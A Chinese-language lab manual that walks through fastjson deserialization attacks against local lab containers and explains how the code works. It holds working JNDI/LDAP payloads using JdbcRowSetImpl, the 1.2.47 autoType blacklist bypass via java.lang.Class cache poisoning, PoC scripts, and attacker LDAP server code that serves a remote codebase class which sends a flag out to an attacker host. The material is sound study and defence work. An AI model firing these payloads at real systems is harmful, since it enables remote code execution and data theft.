# Fastjson 反序列化 · 练习手册

> 适用靶场：`/Users/liyuhang/代码库/靶场/fastjson/`
> 建议顺序：L1 → L2 → L3 → L4。前两关共用 19600 端口，第三关换 19601，第四关换 19602。

---

## 1. 这个靶场到底在练什么

一句话：**JSON 里的一个字符串，怎么变成目标 JVM 里的一段代码执行。**

fastjson 是阿里开源的 Java JSON 库。它有一个别的库没有的"贴心"功能：JSON 里写 `@type`，
它就按这个名字去实例化类。这本意是让接口能直接收多态对象，结果变成了一个远程选类器：
攻击者说实例化哪个类，它就实例化哪个类。

本靶场把这条链拆成四个问题：

- L1：`@type` 真的能选中任意类吗？—— 让目标回连 LDAP 证明。
- L2：选中之后，setter 的副作用能走到 RCE 吗？—— 读容器内 flag。
- L3：加了黑名单之后，还能不能把类"洗"进白名单？—— 1.2.47 绕过。
- L4：什么叫根治？—— safeMode 下连回连都不该有。

---

## 2. 前置：三个概念，一层层来

### 2.1 `@type` 是什么

它不是 JSON 标准字段，是 fastjson 自己的私有约定。

普通的 JSON：

```json
{"name": "seclab", "age": 1}
```

带 `@type` 的 JSON：

```json
{"@type": "com.example.User", "name": "seclab", "age": 1}
```

第二个的意思不是"有个字段叫 @type"，而是"把后面这些键值塞进 `com.example.User` 这个类的对象里"。
fastjson 看到 `@type` 会走一条叫 **autoType** 的逻辑：

1. 读出 `@type` 的字符串值
2. 调 `ParserConfig.checkAutoType(className)` 做检查
3. 通过后 `Class.forName` 加载类
4. 按类里的 setter 方法名，把 JSON 的其余键一个个调进去

第 4 步是关键：**"给对象赋值"在 Java 里就是"调 setter"，而 setter 里可以写任意代码。**

### 2.2 为什么 `JdbcRowSetImpl` 是经典入口

`com.sun.rowset.JdbcRowSetImpl` 是 JDK 自带的类（`javax.sql.rowset` 的实现），不需要目标项目额外引依赖。
它有两个普通的 setter：

```java
setDataSourceName(String url)   // 只是把 url 存进字段，无副作用
setAutoCommit(boolean b)        // 会调 connect() → 真的去连数据库
```

`connect()` 里的核心一行是：

```java
conn = DriverManager.getConnection(dataSourceName, ...);
```

而 JDBC URL 支持 `ldap://` / `rmi://` 这种 JNDI 协议。于是链路变成：

```
JSON 的 dataSourceName  →  setDataSourceName  →  存进对象
JSON 的 autoCommit=true →  setAutoCommit      →  connect()
                                               →  InitialContext.lookup("ldap://...")
                                               →  目标 JVM 主动连到我们的 LDAP
```

**注意字段顺序**：`dataSourceName` 必须在 `autoCommit` 前面。否则 `connect()` 时 URL 还是空的。
fastjson 按 JSON 文本里字段出现的顺序处理，所以 payload 的写法是有讲究的——不是字典序，是书写顺序。

### 2.3 JNDI Reference 和 codebase

我们 LDAP 服务回的不是"数据库连接"，而是一个 **JNDI Reference**，大致是这几条属性：

```
objectClass   = javaNamingReference
javaClassName = java.lang.String
javaFactory   = L2
javaCodeBase  = http://attacker:8000/
```

JNDI 客户端拿到这个结构后：

1. 看到 `javaNamingReference`，知道这是个"工厂引用"
2. 按 `javaCodeBase` 去 HTTP 下载 `L2.class`
3. `Class.forName("L2", true, ...)` —— 第二个参数 true 表示**执行静态初始化块**
4. 把类转成 `ObjectFactory` 调 `getObjectInstance`

第 3 步就是 RCE 的落点。我们的 `L2.java` 静态块里只有一句有意义的代码：读 `/flag_l2` 然后 POST 回 attacker。
真实攻击里这一句换成反弹 shell 或写 webshell，原理完全一样。

**为什么 `L2.java` 要 `implements ObjectFactory`**：不实现的话，静态块照样执行、flag 照样到手，
但第 4 步强转会抛 `ClassCastException`，目标日志一大片红。实现接口并让 `getObjectInstance` 返回 null，
lookup 就能安静地正常结束。

### 2.4 `trustURLCodebase` 这个开关

JDK 8u191 / 11.0.1 之后，JNDI 默认禁止从远程 codebase 加载类（防的就是 Log4Shell 这类攻击）。
现在能拉到的 `eclipse-temurin:8-jdk` 都远新于 8u191，所以靶场在 19600 / 19601 显式加了：

```
-Dcom.sun.jndi.ldap.object.trustURLCodebase=true
```

这不是作弊，是还原 2019 年那批 RCE 的原始 JDK 环境。19602 上这个开关是关的，
但那一关本来就该被 safeMode 挡在 JNDI 之前，开不开都不影响结论。

---

## 3. 起环境

```bash
./fastjson/up.sh
```

`up.sh` 里做了三级回退（默认 buildx → 临时 buildx 状态目录 → 经典 builder），
因为这台机器上 `~/.docker/buildx` 偶尔不可写，直接 `docker compose up --build` 会报
`failed to update builder last activity time`。为什么保留这个回退：省得每次手拼 `BUILDX_CONFIG`。

起来之后确认四件事：

```bash
curl -s http://127.0.0.1:19600/      # 1.2.24
curl -s http://127.0.0.1:19601/      # 1.2.47
curl -s http://127.0.0.1:19602/      # 1.2.83
curl -s http://127.0.0.1:19609/      # attacker
```

前三条会回显 `label=` 和 `safeMode=`，第四条是 attacker 的说明页。
为什么先手工 curl 一遍：PoC 报 FAIL 时，你能立刻分清是"靶场没起来"还是"payload 不对"。

---

## 4. L1 · JNDI 探测（19600，1.2.24）

### 4.1 思路

先别想着拿 flag。问一个更小的问题：**`@type` 能不能让目标 JVM 主动连到我？**

payload：

```json
{
  "@type": "com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName": "ldap://attacker:1389/probe",
  "autoCommit": true
}
```

为什么用 `/probe` 而不是 `/L2`：attacker 的 LDAP 服务对 `probe` 这个 base DN 只回一个空引用，
**不给 `javaCodeBase`**。这样目标只会留下一条 LDAP 回连记录，不会下载恶意类。
L1 和 L2 共用 19600 端口，靠这个路径区分，否则两关会串味——探测那一步就顺手把 RCE 打了。

### 4.2 动手

```bash
python3 fastjson/poc/01_probe.py
```

或者手工：

```bash
curl -X POST http://127.0.0.1:19600/parse \
  -H 'Content-Type: application/json' \
  --data '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/probe","autoCommit":true}'

curl -s http://127.0.0.1:19609/events | python3 -m json.tool
```

### 4.3 应该看到什么

`/events` 里有一条 `ldap_search`，`base` 是 `probe`；前面还有 `ldap_bind`。
目标 HTTP 响应大概率是 `parse=ERROR`——**这是正常的**，原因见第 9 节。

---

## 5. L2 · 完整 RCE（19600，1.2.24）

### 5.1 思路

把 `/probe` 换成 `/L2`，其余一字不改。attacker 这次会回完整的 JNDI Reference：

```
javaFactory  = L2
javaCodeBase = http://attacker:8000/
```

目标 JVM 从 codebase 下载 `L2.class`，静态块读 `/flag_l2`，POST 回 `/collect`。

### 5.2 动手

```bash
python3 fastjson/poc/02_rce.py
```

### 5.3 判据

`/events` 里出现：

- `ldap_search`，base = `L2`
- `codebase`，file = `/L2.class`
- `collect`，body = `L2 SECLAB{FASTJSON_1224_JNDI_RCE}`

L1 和 L2 用的是**同一个端口、同一个 payload 模板、只差一个路径**。
这三行事件正好把 L1 那张"回连图"补完整了：回连只是第一步，codebase + 静态块才是 RCE。

---

## 6. L3 · autoType 黑名单绕过（19601，1.2.47）

### 6.1 1.2.47 改了什么

1.2.25 起 fastjson 加了 autoType 黑名单，`com.sun.rowset.JdbcRowSetImpl` 在名单里。
所以 L2 的 payload 原样打到 19601，会在 `checkAutoType` 阶段被拒，连 LDAP 都不会回连。

### 6.2 绕过的核心：把危险类塞进 mapping 缓存

1.2.47 有个缺陷，分两步利用：

第一步，解析 `java.lang.Class` 这个"看起来无害"的类时，
fastjson 的 `ClassDeserializer` 会把 `val` 指定的类名通过 `TypeUtils.addMapping` 注册进全局映射表：

```json
{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}
```

第二步，再写一次 `@type`，这次直接写危险类：

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl", ... }
```

`checkAutoType` 的逻辑是先查 mapping 缓存，缓存命中就直接返回类、跳过黑名单。
第一步已经把 `JdbcRowSetImpl` 塞进缓存了，所以第二步畅通无阻。

### 6.3 完整 payload

```json
{
  "a": {
    "@type": "java.lang.Class",
    "val": "com.sun.rowset.JdbcRowSetImpl"
  },
  "b": {
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "ldap://attacker:1389/L3",
    "autoCommit": true
  }
}
```

为什么外层用 `a` / `b` 两个键：fastjson 按 JSON 文本顺序处理字段，`a` 必须先被解析完，
`b` 才能命中缓存。写成 `b` 在前就不通了——这不是玄学，是"先污染缓存，再利用缓存"的时序要求。

### 6.4 动手与判据

```bash
python3 fastjson/poc/03_bypass.py
```

`/events` 里应该出现 `collect`，body = `L3 SECLAB{FASTJSON_1247_AUTOTYPE_BYPASS}`。
flag 和 L2 不同也是故意的：证明这是 19601 那个 JVM 读出来的，不是拿 L2 的结果冒充。

---

## 7. L4 · 修复对照（19602，1.2.83 + safeMode）

### 7.1 safeMode 和黑名单不是一回事

黑名单的思路是"列出坏类名"。它的死穴是：总有办法让检查函数看到的是好名字、实际加载的是坏类——
L3 就是把这个死穴具体化了。

safeMode 的思路是"不让你指定类"：

```bash
-Dfastjson.parser.safeMode=true
```

开了之后，任何 `@type` 都会被直接拒绝，连 `java.lang.Class` 这种入口也不放行。
所以 L3 的 payload 在这里应该连 LDAP 回连都产生不了。

### 7.2 反向判据

```bash
python3 fastjson/poc/04_hardened.py
```

这一关**打不通才算通过**：

- `/events` 里没有 `ldap_search`
- 目标响应是 `parse=ERROR`，`detail` 里提到 `safeMode` 或 `autoType`

为什么用反向判据：正向的"成功"证据是外带事件，修复关没有事件，只能证明"该发生的没发生"。
同时必须检查响应里确实有拒绝提示——否则可能是靶场挂了导致的假通过。

---

## 8. 四关串起来看

```
1.2.24  @type 全开        → 直接指定 JdbcRowSetImpl → JNDI → codebase → 静态块 → flag
1.2.47  有黑名单           → 黑名单拦 JdbcRowSetImpl
                            → 但 java.lang.Class 能污染 mapping 缓存
                            → 第二次 @type 命中缓存跳过检查 → 同样的 RCE → flag
1.2.83  safeMode           → @type 整个机制被关掉 → 连回连都没有
```

三个版本，一个变量：攻击者能多大程度上"指定类"。
L1/L2 是完全能，L3 是绕一下还能，L4 是完全不能。

---

## 9. 错误推理链复盘（这一节是重点）

下面每一条都是很自然的想法，但被实测事件推翻。保留旧结论原文，是为了下次遇到同类现象时能想起来。

### ① 「响应抛异常了，就是没打成功」

- **旧结论**：`curl` 回来 `parse=ERROR`，flag 也没在响应里，说明 payload 没生效。
- **新证据**：同一时刻 `/events` 里有 `ldap_search(base=L2)`、`codebase(/L2.class)`、`collect(L2 SECLAB{...})`。
- **为什么错**：fastjson 在 `JdbcRowSetImpl.connect()` 里发起 lookup，LDAP 返回 Reference 后
  JNDI 尝试把它转成对象，这一步可能抛异常，fastjson 再包一层 `JSONException`。
  但异常是在 lookup **之后**才抛的。HTTP 响应是服务端 catch 完才生成的，天然晚于外带。
- **结论**：这类漏洞的判据必须是"带外证据"（LDAP 事件、DNSLog、HTTP 回连），不是响应体。

### ② 「1.2.47 有黑名单，所以直接打 JdbcRowSetImpl 就行不通，只能换别的 gadget」

- **旧结论**：被拦了就得找 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` 之类的本地 gadget。
- **新证据**：`java.lang.Class` + `val` 两步 payload 在 19601 上拿到了 L3 flag，用的还是 `JdbcRowSetImpl`。
- **为什么错**：混淆了"类名被拦"和"类不能被加载"。黑名单只检查 `@type` 的字符串值，
  而 `checkAutoType` 有一条第 0 步："先查 mapping 缓存，命中就直接返回"。缓存是 L3 自己污染的。
- **结论**：绕过黑名单的第一思路不是找新 gadget，是找"能让检查函数看到 A、实际加载 B"的入口。

### ③ 「JDK 8u191 以后默认禁了远程 codebase，所以 fastjson JNDI 在实战里已经废了」

- **旧结论**：复现不出来就是版本太新，得去找老 JDK。
- **新证据**：靶场用的正是新版 `eclipse-temurin:8-jdk`，显式开 `trustURLCodebase=true` 后才打通；
  关掉它，L1 的 LDAP 回连**依然发生**，只是没有 `codebase` 事件。
- **为什么错**：把"RCE 失败"等同于"漏洞不存在"。JNDI lookup 这一步不受这个开关影响，
  禁的只是"从远程 URL 加载类"。真实环境里还有 classpath 里已有 factory 类的本地利用路线。
- **结论**：回连能证明入口存在；RCE 需要额外的类加载条件。两件事分开判。

### ④ 「`@type` 是 JSON 标准里规定的字段」

- **旧结论**：换成 Gson / Jackson 也能用同样 payload。
- **新证据**：只有调 `JSON.parseObject(String)` 这条路径会认 `@type`；
  目标代码里若改成 `parseObject(body, User.class)` 指定目标类型，同样的 JSON 就只是个多出来的属性。
- **为什么错**：把库的私有约定当成了数据格式标准。
- **结论**：这是**库特性**导致的漏洞，不是 JSON 协议的问题。换库或换 API 写法就能断掉入口。

### ⑤ 「L1 探测成功后应该也能顺手读到 flag」

- **旧结论**：既然 `@type` 都通了，为什么 `01_probe.py` 不输出 flag？
- **新证据**：`probe` 路径下 attacker 只回空 Reference，没有 `javaCodeBase`，`codebase` 事件为 0。
- **为什么错**：靶场**故意**这样设计，让 L1 只证明回连、L2 才证明代码执行。
  两个能力被拆成两个关卡，才能分别建立判据。
- **结论**：看到"缺了某个事件"时，先确认是不是环境刻意控制的，别急着改 payload。

### ⑥ 「4 关全 PASS 就说明我理解原理了」

- **真相**：脚本只是在检查事件里有没有特定字符串。
  真正的理解标志是：给你一个没见过的 JSON 库，你能说出"它有没有 `@type` 这种指定类的入口、
  这个入口的检查逻辑有没有第 0 步捷径、判据该看响应还是看带外"。
- **建议**：把 `poc/` 里的四个脚本删掉，只用 `curl` + `/events` 重打一遍 L1~L3。

### ⑦ 「L2 的裸 payload 打到 19601 也能成功，所以 1.2.47 根本不需要绕过」

- **旧结论**（实测踩过）：在同一台靶场上先把 L3 的两段式 payload 打进 19601，
  再把 L2 的裸 payload 打到同一个 19601，居然也拿到了 flag，
  于是得出"JdbcRowSetImpl 不在黑名单里、L3 是多余的"这个错误结论。
- **新证据**：改用**每次全新 JVM 进程**做严格对照（`java -cp ... ProbeParse <payload>`，
  跑完即退），三次结果完全不同：
  - 裸 payload → `autoType is not support. com.sun.rowset.JdbcRowSetImpl`，attacker 零事件
  - `a` 在前 → `set property error, autoCommit`，但 LDAP/codebase/collect 三件齐全
  - `b` 在前 → `autoType is not support`，零事件
- **为什么错**：fastjson 的 `TypeUtils.addMapping` 写进的是**全局静态缓存**，
  生命周期跟着 JVM 进程走，不跟单条请求走。先打的 L3 payload 里
  `java.lang.Class` + `val` 已经把 `JdbcRowSetImpl` 塞进了缓存；
  再打裸 payload 时 `checkAutoType` 第 0 步查缓存直接命中，跳过了黑名单检查。
  这是**状态污染导致的假阳性**，不是 1.2.47 的默认行为。
- **结论**：验证"某种防护是不是真的生效"，必须保证每次测试从干净状态开始。
  对 fastjson 这种带全局缓存的库，"干净状态"意味着**重启 JVM**，
  光清 attacker 的 `/events` 没用——那只是清了观测记录，没清目标进程的内存。
- **实操影响**：想亲眼看到"裸 payload 被拦"的对照现象，
  先 `docker restart fastjson-app` 重启三个 JVM，再按 L3 顺序打。
  否则你会掉进和第 ⑦ 条一样的坑。

---

## 10. 怎么修

按"从治标到治本"排序：

1. **升级 fastjson 到 1.2.83 或更高**，这是前提。老版本即使配了别的缓解也可能被新绕过打穿。
2. **开 safeMode**：`-Dfastjson.parser.safeMode=true` 或 `ParserConfig.getGlobalInstance().setSafeMode(true)`。
   这是根治——关掉 autoType 机制本身，而不是跟黑名单玩猫鼠游戏。
3. **换库**：Jackson / Gson 默认没有"JSON 指定类"这种行为。
   如果确实需要多态，用 Jackson 的 `@JsonTypeInfo` + 显式白名单，别用全局 autoType。
4. **不要调 `JSON.parseObject(String)` 处理完全不可信的输入**：
   能指定目标类型就指定（`parseObject(body, User.class)`），
   并在外层用 schema / 字段白名单先过一遍。
5. **网络层兜底**：出站限制 LDAP/RMI 到任意地址、给 JVM 进程最小权限、容器内不放可读的敏感文件。
   这些都是纵深防御，不能替代 1~3。

一个容易踩的坑：只升版本不开 safeMode。1.2.83 的默认配置下 autoType 仍然可用（只是黑名单更全），
只有显式开 safeMode 才是 L4 演示的那种"彻底关掉"。

---

## 11. Payload 速查

**L1 探测**（19600）：

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/probe","autoCommit":true}
```

**L2 RCE**（19600）：

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/L2","autoCommit":true}
```

**L3 绕过**（19601）：

```json
{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/L3","autoCommit":true}}
```

**L4 对照**（19602）：把 L3 的 payload 原样打过去，期望没有任何 LDAP 事件。

三个 payload 的公共骨架永远一样：`@type` 选类 → setter 存 URL → setter 触发 connect。
变的只有"怎么让 `@type` 被放行"。

---

## 12. 常见坑

- **打完没事件**：先 `curl 19609/` 确认 attacker 活着；再 `curl 19609/reset` 清一次；
  最后 `docker logs fastjson-app` 看有没有 `ClassNotFoundException`。
- **`dataSourceName` 写在 `autoCommit` 后面**：`connect()` 时 URL 为空，不会有 LDAP 回连。
- **L3 把 `b` 写在 `a` 前面**：缓存还没污染就被检查，直接被黑名单拦掉。
- **同一 JVM 里反复测 L3，"裸 payload 怎么也能过"**：`TypeUtils.addMapping` 是全局静态缓存，
  第一次成功绕过后会一直留到 JVM 重启。想重做对照，先 `docker restart fastjson-app`。
  只调 `/reset` 清事件没用——那只清观测记录，不清目标进程内存。详见第 9 节第 ⑦ 条。
- **宿主机 port 冲突**：19600~19602、19609 这几个端口和仓库里其他靶场都不重叠
  （现有最高是 19502）。若仍冲突，改 `compose.yml` 里的宿主映射，容器内部端口不用动。
- **网络起不来，报 `all predefined address pools have been fully subnetted`**：
  这台机器上 Docker 默认的 `172.17~172.31` 地址池已被十几个靶场占满。
  `compose.yml` 里已手动固定 `10.88.4.0/24`（和 tunnel-lab / egress-beacon 的写法一致），
  别删掉那段 `ipam`。如果 `10.88.4.0/24` 也被别的靶场占了，换一个同段的空闲 /24 即可。
- **attacker 起不来，`exec: python3: not found`**：
  `eclipse-temurin:8-jdk` 里没有 python3。`attacker/Dockerfile` 用两阶段构建解决了：
  第一阶段只用 JDK 编译 class，第二阶段用 `python:3.12-slim` 跑标准库服务。
  别把这两个阶段合并。
- **想看原始 LDAP 报文**：`/events` 里的 `ldap_raw` 事件有 BER 十六进制，
  可以对着 TLV（tag + length + value）逐字节拆，这就是 `attacker/server.py` 手写编解码的价值。

---

## 13. 脚本逐行解读（附真实源码）

这一章讲"靶场里的脚本到底怎么写的"。全部 Python 标准库，零 `pip install`。
按你习惯的顺序来：**脚本整体 → 单个函数 → 单个变量 → 某个语法点**。

### 13.0 先看全局：脚本分三层

- **底层 `poc/_util.py`**：发 HTTP 请求、查事件、清事件，四关共用。
- **中间层 `poc/01_probe.py` ~ `04_hardened.py`**：组装 payload + 写判据，四个文件同一个模板。
- **顶层 `poc/verify.py`**：一键调度四关，打印结果表。
- **服务端两个**：`attacker/server.py`（攻击者 LDAP + HTTP）、`app/Main.java`（受害者）。
- **运维两个**：`up.sh`（构建启动）、`setup.sh`（等服务就绪 + 清事件）。

---

### 13.1 `_util.py` — 所有关卡的地基

整体作用：把"发 HTTP 请求"封装成函数，四关脚本只管业务（payload 和判据）。

#### `post_json()`（21–37 行）

```python
def post_json(port, payload, path="/parse", timeout=15):
    """把 payload 以 raw JSON body 发给目标，返回响应文本。"""
    data = payload.encode("utf-8") if isinstance(payload, str) \
        else json.dumps(payload, ensure_ascii=False).encode("utf-8")
    req = urllib.request.Request(
        "http://127.0.0.1:%d%s" % (port, path),
        data=data,
        headers={"Content-Type": "application/json; charset=utf-8"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace")
    except Exception as e:
        return "<network error: %s>" % e
```

- **`data = A if 条件 else B`（23–24 行）**：条件表达式。传进来是字符串（现成的 JSON）就直接编码，传进来是字典就先 `json.dumps` 序列化。**为什么兼容两种**：四关脚本传字典，`curl` 手工对照传字符串。
- **`ensure_ascii=False`**：中文不转成 `\uXXXX`，payload 里没中文，但留着方便你塞中文探测。
- **`urllib.request.Request(...)`（25–30 行）**：标准库拼请求，不用 requests。`method="POST"` 必须显式写，否则有 `data` 时虽然是 POST，写出来更清楚。
- **`with ... as r`（32 行）**：上下文管理器，请求结束自动关连接。
- **三层兜底（34–37 行）**：`HTTPError` 捕获 4xx/5xx，`Exception` 捕获网络断开。**关键取舍**：全 `return` 字符串，不 `raise`。这样判题脚本永远拿得到结果，网络抖动不会让整轮验证崩掉。

#### `get_events()` / `reset()`（40–52 行）

```python
def get_events():
    try:
        with urllib.request.urlopen(ATTACKER + "/events", timeout=5) as r:
            return json.loads(r.read().decode("utf-8"))
    except Exception:
        return []


def reset():
    try:
        urllib.request.urlopen(ATTACKER + "/reset", timeout=5).read()
    except Exception:
        pass
```

- `ATTACKER = "http://127.0.0.1:19609"`（18 行）：模块级常量，改端口只动这一处。
- `except: return []`：attacker 没起来时安静降级成"没有事件"。为什么不抛异常：L4 的判据本来就是"不该有事件"，服务没起和服务正常在 L4 看来都是空列表——所以 L4 额外检查了响应里的拒绝提示来防假通过。

#### `wait_events(pred, ...)`（55–64 行）— 最值得看懂的一个

```python
def wait_events(pred, timeout=8, interval=0.3):
    """轮询事件列表直到 pred(events) 为真，返回 (是否满足, 最近一次事件快照)。"""
    deadline = time.time() + timeout
    snap = []
    while time.time() < deadline:
        snap = get_events()
        if pred(snap):
            return True, snap
        time.sleep(interval)
    return False, snap
```

- **`pred` 是函数参数**：调用方把一个函数传进来，它负责判断"事件够了没"。这叫回调。
- **`deadline = time.time() + timeout`（57 行）**：算绝对截止时间，比"循环 N 次"准。
- **为什么轮询而不是 `sleep(3)` 一次了事**：JNDI 外带几十毫秒到几秒都可能，轮询既快又不会漏；固定 3 秒既慢又可能不够。

#### `has_search()` / `has_collect()`（71–86 行）

```python
def has_search(events, base_contains=None):
    """events 里有没有 LDAP SearchRequest，可选按 base DN 关键字过滤。"""
    for e in events:
        if e.get("kind") == "ldap_search":
            if base_contains is None or base_contains.lower() in str(e.get("base", "")).lower():
                return True
    return False


def has_collect(events, text_contains=None):
    """events 里有没有恶意类回传的 flag。"""
    for e in events:
        if e.get("kind") == "collect":
            if text_contains is None or text_contains in str(e.get("body", "")):
                return True
    return False
```

- **`e.get("kind")` 而不是 `e["kind"]`**：字典没这个键时返回 `None`，不抛 `KeyError`。事件是 attacker 动态生成的，字段不一定齐全。
- **`base_contains=None` 默认参数**：不传就只判断事件类型，传了就再按内容过滤。L1 传 `"probe"` 就是靠这个区分。

#### `result()`（89–93 行）

```python
def result(level, ok, detail):
    """统一输出一行判题结果，verify.py 也读它。"""
    mark = "PASS" if ok else "FAIL"
    print("[%s] %-28s %s" % (mark, level, detail))
    return ok
```

- **`"%-28s"`**：左对齐、宽度 28，让四关的 PASS/FAIL 排成一列。
- 返回 `ok` 是因为 `verify.py` 靠这个返回值统计失败关数。

---

### 13.2 四关脚本 — 同一个三段式模板

以 `03_bypass.py` 为例。四关结构完全一致：**常量 → `run()` → `__main__`**。

```python
from _util import post_json, reset, wait_events, has_collect, result

PORT = 19601
FLAG = "SECLAB{FASTJSON_1247_AUTOTYPE_BYPASS}"
PAYLOAD = {
    "a": {
        "@type": "java.lang.Class",
        "val": "com.sun.rowset.JdbcRowSetImpl",
    },
    "b": {
        "@type": "com.sun.rowset.JdbcRowSetImpl",
        "dataSourceName": "ldap://attacker:1389/L3",
        "autoCommit": True,
    },
}


def run():
    reset()
    resp = post_json(PORT, PAYLOAD)
    ok, events = wait_events(lambda es: has_collect(es, "SECLAB"))
    got = ""
    for e in events:
        if e.get("kind") == "collect":
            got = e.get("body", "")
    detail = "flag=%s | 目标响应 %.90s" % (got or "<无>", resp.replace("\n", " "))
    return result("L3 绕过/1.2.47", ok and FLAG in got, detail)


if __name__ == "__main__":
    raise SystemExit(0 if run() else 1)
```

- **为什么拆出 `run()`**：`verify.py` 要 import 这些模块再调 `run()`。逻辑若写在文件顶层，一导入就执行了。
- **`from _util import ...`**：直接把名字拿进来，调用时写 `reset()` 而不是 `_util.reset()`。能找到是因为 Python 把脚本所在目录加进搜索路径。
- **`PAYLOAD` 写成嵌套字典**：对应 JSON 的两段结构。**Python 字典保持插入顺序**，所以 `a` 写在 `b` 前 = JSON 里 `a` 在前——这正是绕过成立的时序（详见 6.3 节）。
- **`lambda es: has_collect(es, "SECLAB")`（39 行）**：`lambda` 是"临时造一个函数"。等价于 `def f(es): return has_collect(es, "SECLAB")` 再传 `f`，只是不用起名。
- **`ok and FLAG in got`（45 行）**：两个条件都要满足。只判断 `ok` 有风险——万一 L2 的 flag 串到 L3 会话里也能过。
- **`%.90s`**：字符串截断到 90 字符，防响应刷屏。`resp.replace("\n", " ")` 把多行响应压成一行方便打印。
- **`got or "<无>"`**：`or` 的经典用法，`got` 是空字符串时显示 `<无>`。
- **`if __name__ == "__main__"`（48–49 行）**：双重身份——被 import 时不执行，单独跑时执行。`raise SystemExit(0 if run() else 1)`：成功退出码 0、失败 1，给 shell 判断用。

四关只有判据不同：

- `01_probe.py:30` → `wait_events(lambda es: has_search(es, "probe"))`，证据是 LDAP 回连。
- `02_rce.py:30` → `has_collect(es, "SECLAB")`，证据是 flag 回传。
- `03_bypass.py:39` → 同上，端口和 payload 换成 1.2.47 的两段式。
- `04_hardened.py:40–43` → 反向判据，源码是：

```python
    time.sleep(1)
    events = get_events()
    no_ldap = not has_search(events)
    # 响应里应该出现 ERROR，且 detail 提到 safeMode 或 autoType
    rejected = "ERROR" in resp and (
        "safeMode" in resp or "autoType" in resp.lower())
    ok = no_ldap and rejected
```

L4 多一个 `time.sleep(1)` 宽限期，防"回连晚到"造成假通过；而且**必须同时检查响应里有拒绝提示**，否则靶场挂了也会"没有事件"，会被误判成通过。

---

### 13.3 `verify.py` — 调度器

```python
MODULES = [
    ("01_probe", "L1 探测 / 1.2.24"),
    ("02_rce", "L2 完整 RCE / 1.2.24"),
    ("03_bypass", "L3 autoType 绕过 / 1.2.47"),
    ("04_hardened", "L4 修复对照 / 1.2.83"),
]


def main():
    print("=" * 68)
    print(" SecLab · Fastjson 靶场验证（4 关）")
    print("=" * 68)
    failed = 0
    for mod_name, title in MODULES:
        try:
            mod = importlib.import_module(mod_name)
            if not mod.run():
                failed += 1
        except Exception as e:
            print("[FAIL] %-28s 脚本异常: %s" % (title, e))
            failed += 1
    print("-" * 68)
    print("结果：%d/4 通过" % (4 - failed))
    return failed


if __name__ == "__main__":
    sys.exit(main())
```

- **`importlib.import_module(mod_name)`（27 行）— 最容易卡住的语法点**：为什么不能写 `import 01_probe`？因为**模块名以数字开头不是合法的 Python 标识符**，语法上写不出来。`importlib` 用字符串导入，绕开这个限制。
- **`mod.run()`（28 行）**：统一接口。四关脚本都暴露 `run()`，`verify.py` 不需要知道每关具体怎么判。
- **`try/except`（26–32 行）**：某关脚本抛异常时打一行 FAIL，继续跑后面三关，不会中途退出。
- **`sys.exit(main())`（39 行）**：把失败关数当退出码返回，shell 里 `$?` 能拿到。

---

### 13.4 `attacker/server.py` — 攻击者基础设施

一个进程跑两个服务，全标准库手写 BER。

#### BER 编解码（45–55 行）

```python
def ber_len(n):
    if n < 0x80:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def tlv(tag, value):
    if isinstance(value, str):
        value = value.encode()
    return bytes([tag]) + ber_len(len(value)) + value
```

- **TLV = Tag + Length + Value**：LDAP 报文就是一串 TLV 套 TLV。
- **`bytes([n])`**：Python 里 `bytes` 是不可变字节序列，`bytes([0x30])` 得到单字节 `b"\x30"`。
- **`0x80 | len(b)`**：长度 ≥ 128 时，首字节最高位置 1，低位写"后面跟几个字节表示长度"。

#### 事件留痕（29–36 行）

```python
EVENTS = []
LOCK = threading.Lock()
CODEBASE = "http://attacker:8000/"


def log(kind, **kw):
    with LOCK:
        EVENTS.append({"t": round(time.time(), 3), "kind": kind, **kw})
```

- **`**kw`**：接收任意关键字参数，所以能写 `log("ldap_search", peer=peer, base=base)` 这种可变字段。
- **`with LOCK`**：LDAP 线程和 HTTP 线程同时写 `EVENTS`，加锁防竞争。

#### LDAP 状态机 `handle()`（142–171 行）

```python
class LdapHandler(socketserver.BaseRequestHandler):
    def handle(self):
        conn = self.request
        conn.settimeout(20)
        peer = self.client_address[0]
        try:
            while True:
                raw = recv_message(conn)
                log("ldap_raw", peer=peer, raw=raw.decode("latin-1", "replace"))

                _, mid, pos = read_tlv(raw, 0)
                msgid = int.from_bytes(mid, "big") if mid else 1
                optag, opval, _ = read_tlv(raw, pos)

                if optag == 0x60:                     # BindRequest
                    log("ldap_bind", peer=peer)
                    conn.sendall(seq(integer(msgid), ldap_result(0x61)))
                    continue

                if optag == 0x63:                     # SearchRequest
                    btag, bval, _ = read_tlv(opval, 0)
                    base = bval.decode("utf-8", "replace") if btag == 0x04 else ""
                    log("ldap_search", peer=peer, base=base)

                    # 查询路径决定下载哪个类；probe 或未知路径只回连、不给 codebase
                    key = base.strip("/").lower()
                    factory = {"l2": "L2", "l3": "L3"}.get(key)
                    for msg in reference_entry(msgid, base, factory):
                        conn.sendall(msg)
                    continue
```

- **`optag` 分支**：`0x60` = BindRequest 回个成功；`0x63` = SearchRequest 按 base DN 决定回什么。
- **`{"l2":"L2","l3":"L3"}.get(key)`（168 行）— L1/L2 不串味的关键**：`probe` 不在字典里 → `factory=None` → `reference_entry` 不回 `javaCodeBase` → 目标不会下载类。
- **`reference_entry`（122–139 行）** 里 `if factory:` 才追加 `javaFactory` 和 `javaCodeBase` 两个属性，这就是开关。

#### HTTP 事件接口（201–243 行）

```python
        if path == "/events":
            with LOCK:
                snapshot = list(EVENTS)
            self._send(200, json.dumps(snapshot, ensure_ascii=False, indent=2),
                       "application/json; charset=utf-8")
